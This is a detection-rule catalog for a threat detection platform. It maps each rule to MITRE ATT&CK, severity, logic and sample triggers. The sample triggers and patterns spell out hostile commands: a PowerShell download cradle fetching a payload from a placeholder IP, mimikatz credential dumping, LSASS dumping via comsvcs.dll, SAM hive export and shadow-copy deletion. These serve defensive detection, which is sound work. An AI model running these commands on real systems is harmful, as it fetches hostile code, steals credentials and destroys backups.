# Detection Rules & Behavioral Signatures Catalog

This document specifies the detection rules, behavioral sequences, and IOC triggers implemented in the **Agentic AI for Autonomous Threat Detection** platform.

---

## 1. Deterministic Detection Rules (Layer 1)

### RULE_BRUTE_FORCE
- **Name**: Authentication Brute Force / Password Guessing
- **MITRE ATT&CK**:
  - Tactics: `TA0006 - Credential Access`
  - Techniques: `T1110.001 (Password Guessing)`, `T1110.003 (Password Spraying)`
- **Severity**: `HIGH`
- **Default Confidence**: 90%
- **Logic**: Counts failed authentication events (`authentication_failed`, Windows Event ID 4625, or `action="deny"`) across a 10-minute sliding window per `user` or `source_ip`.
- **Threshold**: $\ge 3$ failures within 10 minutes.
- **Sample Trigger**: Distributed SSH or RDP credential stuffing against `alice` from `203.0.113.15`.

---

### RULE_SUSPICIOUS_POWERSHELL
- **Name**: Suspicious PowerShell Script Execution & Download Cradles
- **MITRE ATT&CK**:
  - Tactics: `TA0002 - Execution`, `TA0005 - Defense Evasion`
  - Techniques: `T1059.001 (PowerShell)`, `T1564 (Hide Artifacts)`
- **Severity**: `HIGH`
- **Default Confidence**: 92%
- **Logic**: Matches process creation where image name is `powershell.exe`/`pwsh.exe` and command line contains known evasive flags or download primitives:
  `-nop`, `-noprofile`, `-noni`, `-noninteractive`, `-w hidden`, `-windowstyle hidden`, `downloadstring`, `downloadfile`, `net.webclient`, `invoke-expression`, `iex`, `certutil -urlcache`.
- **Sample Trigger**: `powershell.exe -NoP -NonI -W Hidden (New-Object Net.WebClient).DownloadString('http://198.51.100.42/payload.ps1')`.

---

### RULE_ENCODED_POWERSHELL
- **Name**: Obfuscated / Base64 Encoded PowerShell Command
- **MITRE ATT&CK**:
  - Tactics: `TA0002 - Execution`, `TA0005 - Defense Evasion`
  - Techniques: `T1059.001 (PowerShell)`, `T1027 (Obfuscated Files or Information)`
- **Severity**: `HIGH`
- **Default Confidence**: 95%
- **Logic**: Regex matching flags `-(?:e|enc|encodedcommand)` followed by base64 character strings of length $\ge 16$.
- **Sample Trigger**: `powershell.exe -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQ...`.

---

### RULE_CREDENTIAL_DUMPING
- **Name**: OS Credential Dumping / LSASS Memory Handle Acquisition
- **MITRE ATT&CK**:
  - Tactics: `TA0006 - Credential Access`
  - Techniques: `T1003.001 (OS Credential Dumping: LSASS Memory)`, `T1003.002 (Security Account Manager)`
- **Severity**: `CRITICAL`
- **Default Confidence**: 98%
- **Logic**:
  1. Process or command line contains known dumping utilities: `mimikatz`, `sekurlsa`, `procdump.exe lsass`, `comsvcs.dll #24`, `pwdump`.
  2. EDR handle access granted against target `lsass.exe` with access masks `0x1010`, `0x1438`, `0x1f0fff`, or `0x1fffff`.
- **Sample Trigger**: `mimikatz.exe sekurlsa::logonpasswords exit`.

---

### RULE_SUSPICIOUS_PROCESS_EXEC
- **Name**: System Recovery Tampering & High-Risk Administrative Discovery
- **MITRE ATT&CK**:
  - Tactics: `TA0040 - Impact`, `TA0005 - Defense Evasion`
  - Techniques: `T1490 (Inhibit System Recovery)`, `T1033 (System Owner/User Discovery)`
- **Severity**: `HIGH` to `CRITICAL`
- **Default Confidence**: 92%
- **Logic**: Detects commands executed to hinder recovery or stage ransomware:
  - `vssadmin.exe delete shadows` (CRITICAL)
  - `bcdedit.exe /set ... bootstatuspolicy ignoreallfailures` (HIGH)
  - `wbadmin.exe delete catalog` (CRITICAL)
  - `reg save HKLM\SAM` (CRITICAL)
- **Sample Trigger**: `vssadmin delete shadows /all /quiet`.

---

### RULE_PRIVILEGE_ESCALATION
- **Name**: Privilege Escalation / Token Elevation / IAM Policy Grant
- **MITRE ATT&CK**:
  - Tactics: `TA0004 - Privilege Escalation`, `TA0003 - Persistence`
  - Techniques: `T1078.004 (Cloud Accounts)`, `T1098 (Account Manipulation)`, `T1134 (Access Token Manipulation)`
- **Severity**: `HIGH`
- **Default Confidence**: 90%
- **Logic**:
  1. Windows Event ID 4672 with special privileges (`SeDebugPrivilege`, `SeImpersonatePrivilege`).
  2. AWS CloudTrail API call `AttachUserPolicy` or `AttachRolePolicy` attaching `AdministratorAccess` or policy containing `*:*`.
- **Sample Trigger**: AWS CloudTrail `AttachUserPolicy` attaching `arn:aws:iam::aws:policy/AdministratorAccess` to an untrusted user.

---

### RULE_SUSPICIOUS_DNS
- **Name**: Suspicious DNS Resolution / High Entropy DGA
- **MITRE ATT&CK**:
  - Tactics: `TA0011 - Command and Control`
  - Techniques: `T1071.004 (DNS C2)`, `T1568.002 (Domain Generation Algorithms)`
- **Severity**: `HIGH`
- **Default Confidence**: 88%
- **Logic**:
  1. Computes Shannon entropy $H = -\sum p_i \log_2(p_i)$ on the domain's primary label. Flags if length $\ge 20$ and entropy $\ge 3.8$.
  2. Explicit C2 naming patterns (`c2-beacon`, `malicious-c2`, `exfil-tunnel`).
- **Sample Trigger**: Query to `xq7k9z1m8p4b2w0v5j3l6y9t1a4r8c.net` (entropy=4.21, length=30).

---

### RULE_LATERAL_MOVEMENT
- **Name**: Lateral Movement via PsExec / Remote Service / WMI
- **MITRE ATT&CK**:
  - Tactics: `TA0008 - Lateral Movement`
  - Techniques: `T1021.002 (SMB/Windows Admin Shares)`, `T1543.003 (Windows Service)`, `T1047 (WMI)`
- **Severity**: `HIGH`
- **Default Confidence**: 92%
- **Logic**:
  1. Windows System Event ID 7045 with service name `PSEXESVC` or binary `psexesvc.exe`.
  2. WMI process creation invoked via CLI (`wmic /node:` or `process call create`).
- **Sample Trigger**: Execution of PsExec remote service on domain controller `DC-01.corp.internal`.

---

### RULE_IMPOSSIBLE_TRAVEL
- **Name**: Impossible Travel / Geographically Infeasible Logins
- **MITRE ATT&CK**:
  - Tactics: `TA0001 - Initial Access`, `TA0006 - Credential Access`
  - Techniques: `T1078 (Valid Accounts)`
- **Severity**: `HIGH`
- **Default Confidence**: 85%
- **Logic**: Detects successive successful authentications (`authentication_success`, Windows 4624) for the same user identity originating from two distinct public IP subnets within $\le 15$ minutes.
- **Sample Trigger**: User `charlie` authenticates from London IP `81.2.69.142`, followed 5 minutes later by authentication from Tokyo IP `133.242.0.1`.

---

## 2. Behavioral Sequence Detectors (Layer 3)

### BEHAVIORAL_COMPROMISE_CHAIN
- **Pattern**:
  $$\text{Stage 1: Failed Logins} \longrightarrow \text{Stage 2: Successful Logon} \longrightarrow \text{Stage 3: Process Execution} \longrightarrow \text{Stage 4: C2 Egress}$$
- **Time Window**: 30 minutes.
- **Severity**: `CRITICAL`
- **Confidence**: 95%
- **Evidence**: Chronological trace linking event IDs across all 4 stages.

---

### BEHAVIORAL_RANSOMWARE_SEQUENCE
- **Pattern**:
  $$\text{Stage 1: Suspicious Script/Proc Spawn} \longrightarrow \text{Stage 2: Volume Shadow Copy Deletion} \longrightarrow \text{Stage 3: High Write / C2 Rendezvous}$$
- **Time Window**: 15 minutes.
- **Severity**: `CRITICAL`
- **Confidence**: 96%

---

### BEHAVIORAL_EXFILTRATION_SEQUENCE
- **Pattern**:
  $$\text{Stage 1: Bulk File Discovery/Read} \longrightarrow \text{Stage 2: Compression/Archiving} \longrightarrow \text{Stage 3: Outbound HTTPS Transfer (> 5MB)}$$
- **Time Window**: 30 minutes.
- **Severity**: `HIGH`
- **Confidence**: 90%
